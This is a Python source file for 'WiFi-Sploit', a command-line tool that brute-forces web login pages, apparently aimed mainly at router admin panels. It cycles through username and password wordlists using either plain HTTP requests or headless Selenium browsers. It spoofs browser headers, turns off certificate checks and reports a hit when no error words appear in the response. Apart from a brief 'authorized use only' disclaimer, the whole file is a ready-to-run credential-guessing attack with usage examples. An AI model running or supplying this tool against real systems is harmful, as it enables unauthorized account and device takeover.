#!/usr/bin/env python3
"""
WiFi-Sploit - Unified CLI for login page brute-forcing
Educational/authorized testing only.
"""

import argparse
import sys
import time
import requests
from urllib.parse import urlparse

# Selenium imports (optional)
try:
    from selenium import webdriver
    from selenium.webdriver.firefox.options import Options as FirefoxOptions
    from selenium.webdriver.chrome.options import Options as ChromeOptions
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    from selenium.common.exceptions import NoSuchElementException, TimeoutException
    SELENIUM_AVAILABLE = True
except ImportError:
    SELENIUM_AVAILABLE = False
    # Define By constants for element config building even without Selenium
    class By:
        ID = "id"
        NAME = "name"
        XPATH = "xpath"
        CSS_SELECTOR = "css selector"
        CLASS_NAME = "class name"
        TAG_NAME = "tag name"

# ANSI Colors
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
RESET = "\033[0m"

BANNER = """__        _______ ____
\\ \\      / /  ___/ ___| YOUR
 \\ \\ /\\ / /| |_  \\___ \\ LOGIN
  \\ V  V / |  _|  ___) |PAGE
   \\_/\\_/  |_|   |____/ SPLOIT"""


def colored_print(text, color):
    return f"{color}{text}{RESET}"


def load_wordlist(filepath, default_path):
    """Load wordlist from file."""
    if not filepath:
        filepath = default_path
    try:
        with open(filepath, "r") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"File not found: {filepath}")
        sys.exit(1)
    except PermissionError:
        print(f"Permission denied: {filepath}")
        sys.exit(1)


def get_expression_set(custom_expressions=None):
    """Get the set of error expressions to detect failed logins."""
    default = {
        "error", "incorrect", "failure", "try", "again", "invalid",
        "failed", "upgrade", "outdated", "browser", "denied", "unauthorized"
    }
    if custom_expressions:
        default.update(custom_expressions)
    return default


class RequestsBruteForcer:
    """Pure requests-based brute forcer (fastest, no JS support)."""

    def __init__(self, url, expression, delay=0, timeout=10, verify_ssl=False):
        self.url = url
        self.expression = expression
        self.delay = delay
        self.timeout = timeout
        self.verify_ssl = verify_ssl

        parsed = urlparse(url)
        self.base_url = f"{parsed.scheme}://{parsed.netloc}/"

        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Referer': self.base_url,
            'Origin': self.base_url,
        })

        if not verify_ssl:
            requests.packages.urllib3.disable_warnings()

    def try_credentials(self, username, password):
        data = {'username': username, 'password': password}
        try:
            response = self.session.post(
                self.url,
                data=data,
                headers={'Referer': self.base_url, 'Origin': self.base_url},
                verify=self.verify_ssl,
                timeout=self.timeout
            )
            content = response.text.lower()

            # Check for browser/upgrade requirements
            if any(kw in content for kw in ["upgrade", "outdated", "browser"]):
                return "browser_required", content

            # Success = no error expressions found
            if not any(expr in content for expr in self.expression):
                return "success", response.text

            return "failed", content

        except requests.exceptions.Timeout:
            return "timeout", None
        except requests.exceptions.SSLError as e:
            return "ssl_error", str(e)
        except requests.exceptions.RequestException as e:
            return "request_error", str(e)

    def close(self):
        self.session.close()


class SeleniumBruteForcer:
    """Selenium-based brute forcer (handles JS, slower)."""

    def __init__(self, url, expression, browser="firefox", headless=True, delay=0,
                 element_config=None, timeout=30):
        if not SELENIUM_AVAILABLE:
            raise RuntimeError("Selenium not installed. Run: pip install selenium")

        self.url = url
        self.expression = expression
        self.delay = delay
        self.timeout = timeout
        self.element_config = element_config or {}
        self.driver = None

        self._init_driver(browser, headless)

    def _init_driver(self, browser, headless):
        if browser.lower() == "chrome":
            options = ChromeOptions()
            if headless:
                options.add_argument("--headless=new")
            options.add_argument("--no-sandbox")
            options.add_argument("--disable-dev-shm-usage")
            self.driver = webdriver.Chrome(options=options)
        else:
            options = FirefoxOptions()
            if headless:
                options.add_argument("--headless")
            self.driver = webdriver.Firefox(options=options)

        self.driver.set_page_load_timeout(self.timeout)
        print(colored_print(f"\r{browser.capitalize()} WebDriver started successfully", YELLOW))

    def _find_element(self, by_type, value):
        """Find element with fallback strategies."""
        try:
            return self.driver.find_element(by_type, value)
        except NoSuchElementException:
            pass

        # Fallback strategies
        fallbacks = [
            (By.XPATH, f"//*[contains(@*, '{value}')]"),
            (By.XPATH, "//button[@type='submit']"),
            (By.XPATH, "//input[@type='submit']"),
            (By.XPATH, "//button[contains(@class, 'btn')]"),
            (By.XPATH, "//button[contains(@class, 'login')]"),
            (By.XPATH, "//button[contains(text(), 'Login')]"),
            (By.XPATH, "//button[contains(text(), 'Sign In')]"),
            (By.XPATH, "//input[@value='Login']"),
            (By.XPATH, "//input[@value='Sign In']"),
        ]

        for method, selector in fallbacks:
            try:
                return self.driver.find_element(method, selector)
            except NoSuchElementException:
                continue

        raise NoSuchElementException(f"Element '{value}' not found with any method")

    def _wait_for_editable(self, by_type, value, timeout=10):
        WebDriverWait(self.driver, timeout).until(
            lambda d: not d.find_element(by_type, value).get_attribute("readonly")
        )

    def try_credentials(self, username, password):
        try:
            self.driver.get(self.url)
            time.sleep(1)  # Initial load

            # Get element configs
            u_by = self.element_config.get("username_by", By.NAME)
            u_val = self.element_config.get("username_value", "username")
            p_by = self.element_config.get("password_by", By.NAME)
            p_val = self.element_config.get("password_value", "password")
            b_by = self.element_config.get("button_by", By.NAME)
            b_val = self.element_config.get("button_value", "button")

            # Find and fill username
            username_input = self._find_element(u_by, u_val)
            self._wait_for_editable(u_by, u_val)
            username_input.clear()
            username_input.send_keys(username)

            # Find and fill password
            password_input = self._find_element(p_by, p_val)
            self._wait_for_editable(p_by, p_val)
            password_input.clear()
            password_input.send_keys(password)

            # Submit
            submit_button = self._find_element(b_by, b_val)
            submit_button.click()

            # Wait for response
            time.sleep(self.delay + 2)

            content = self.driver.page_source.lower()

            if not any(expr in content for expr in self.expression):
                return "success", self.driver.page_source

            return "failed", content

        except TimeoutException:
            return "timeout", None
        except Exception as e:
            return "error", str(e)

    def close(self):
        if self.driver:
            self.driver.quit()


def run_bruteforce(args):
    """Main brute force loop."""
    expression = get_expression_set(args.custom_expr)

    # Load wordlists
    usernames = load_wordlist(args.users, "username.txt")
    passwords = load_wordlist(args.passwords, "password.txt")

    total = len(usernames) * len(passwords)
    print(f"Loaded {len(usernames)} usernames, {len(passwords)} passwords")
    print(f"Total combinations: {total}")
    print(f"Target: {args.url}")
    print(f"Delay: {args.delay}s")
    print("-" * 50)

    # Initialize forcer
    if args.mode == "requests":
        forcer = RequestsBruteForcer(
            args.url, expression,
            delay=args.delay, timeout=args.timeout, verify_ssl=args.verify_ssl
        )
    else:  # selenium or auto
        forcer = SeleniumBruteForcer(
            args.url, expression,
            browser=args.browser, headless=not args.no_headless,
            delay=args.delay, element_config=args.element_config,
            timeout=args.timeout
        )

    combinations_tested = 0
    start_time = time.time()

    try:
        for username in usernames:
            for password in passwords:
                combinations_tested += 1
                elapsed = time.time() - start_time
                rate = combinations_tested / elapsed if elapsed > 0 else 0

                sys.stdout.write(
                    f"\r{colored_print(f'[{combinations_tested}/{total}]', BLUE)} "
                    f"Trying: {username}:{password} "
                    f"({rate:.1f} attempts/s)"
                )
                sys.stdout.flush()

                status, content = forcer.try_credentials(username, password)

                if status == "success":
                    print(f"\n\n{colored_print('SUCCESS!', GREEN)}")
                    print(f"Username: {username}")
                    print(f"Password: {password}")
                    print(f"Response: {content[:500]}...")
                    return 0
                elif status == "browser_required":
                    print(f"\n{colored_print('[!] Page requires browser/JS', YELLOW)}")
                    print("Switch to --mode selenium or --mode auto")
                    return 1
                elif status in ("ssl_error", "request_error", "error"):
                    print(f"\n{colored_print(f'[!] Error: {content}', RED)}")
                    if args.stop_on_error:
                        return 1

                if args.delay > 0:
                    time.sleep(args.delay)

    except KeyboardInterrupt:
        print(f"\n\n{colored_print('Interrupted by user', RED)}")
        print(f"Tested {combinations_tested}/{total} combinations")
        return 130
    finally:
        forcer.close()

    print(f"\n\n{colored_print('Completed - no valid credentials found', RED)}")
    print(f"Tested {combinations_tested}/{total} combinations")
    return 1


def build_element_config(args):
    """Build element config dict from CLI args."""
    by_map = {
        "id": By.ID, "name": By.NAME, "xpath": By.XPATH,
        "css": By.CSS_SELECTOR, "class": By.CLASS_NAME, "tag": By.TAG_NAME
    }

    config = {}
    if args.username_by and args.username_value:
        config["username_by"] = by_map.get(args.username_by, By.NAME)
        config["username_value"] = args.username_value
    if args.password_by and args.password_value:
        config["password_by"] = by_map.get(args.password_by, By.NAME)
        config["password_value"] = args.password_value
    if args.button_by and args.button_value:
        config["button_by"] = by_map.get(args.button_by, By.NAME)
        config["button_value"] = args.button_value

    return config if config else None


def main():
    parser = argparse.ArgumentParser(
        description="WiFi-Sploit - Login page brute forcer (educational/authorized use only)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Basic requests-based attack
  python3 wfs_cli.py -u http://192.168.1.1 -U users.txt -P pass.txt

  # Selenium with custom elements
  python3 wfs_cli.py -u http://192.168.1.1 --mode selenium \\
    --username-by id --username-value user \\
    --password-by id --password-value pass \\
    --button-by xpath --button-value "//button[@type='submit']"

  # With rate limiting
  python3 wfs_cli.py -u http://target/login -U users.txt -P pass.txt --delay 2

  # Custom error expressions
  python3 wfs_cli.py -u http://target/login -U users.txt -P pass.txt \\
    --expr "login failed" --expr "access denied"
        """
    )

    # Required
    parser.add_argument("-u", "--url", required=True, help="Target login page URL")

    # Wordlists
    parser.add_argument("-U", "--users", default="username.txt", help="Usernames wordlist (default: username.txt)")
    parser.add_argument("-P", "--passwords", default="password.txt", help="Passwords wordlist (default: password.txt)")

    # Mode
    parser.add_argument("--mode", choices=["requests", "selenium", "auto"], default="auto",
                       help="Attack mode: requests (fast, no JS), selenium (slow, JS), auto (try requests first)")
    parser.add_argument("--browser", choices=["firefox", "chrome"], default="firefox",
                       help="Browser for selenium mode")
    parser.add_argument("--no-headless", action="store_true", help="Show browser window")

    # Element configuration (for selenium)
    parser.add_argument("--username-by", choices=["id", "name", "xpath", "css", "class", "tag"],
                       help="Username element locator strategy")
    parser.add_argument("--username-value", help="Username element locator value")
    parser.add_argument("--password-by", choices=["id", "name", "xpath", "css", "class", "tag"],
                       help="Password element locator strategy")
    parser.add_argument("--password-value", help="Password element locator value")
    parser.add_argument("--button-by", choices=["id", "name", "xpath", "css", "class", "tag"],
                       help="Submit button locator strategy")
    parser.add_argument("--button-value", help="Submit button locator value")

    # Timing
    parser.add_argument("--delay", type=float, default=0, help="Delay between attempts (seconds)")
    parser.add_argument("--timeout", type=int, default=10, help="Request/page load timeout (seconds)")

    # SSL/Verification
    parser.add_argument("--verify-ssl", action="store_true", help="Verify SSL certificates")

    # Expressions
    parser.add_argument("--expr", "--expression", action="append", dest="custom_expr",
                       help="Custom error expression (can use multiple times)")

    # Behavior
    parser.add_argument("--stop-on-error", action="store_true", help="Stop on request errors")

    args = parser.parse_args()

    # Build element config for selenium
    args.element_config = build_element_config(args)

    # Validate selenium requirements
    if args.mode in ("selenium", "auto") and not SELENIUM_AVAILABLE:
        print(colored_print("[!] Selenium not installed. Install with: pip install selenium", RED))
        print("Falling back to requests mode...")
        args.mode = "requests"

    print(BANNER)
    print(colored_print("WiFi-Sploit - Educational/Authorized Use Only\n", YELLOW))

    return run_bruteforce(args)


if __name__ == "__main__":
    sys.exit(main())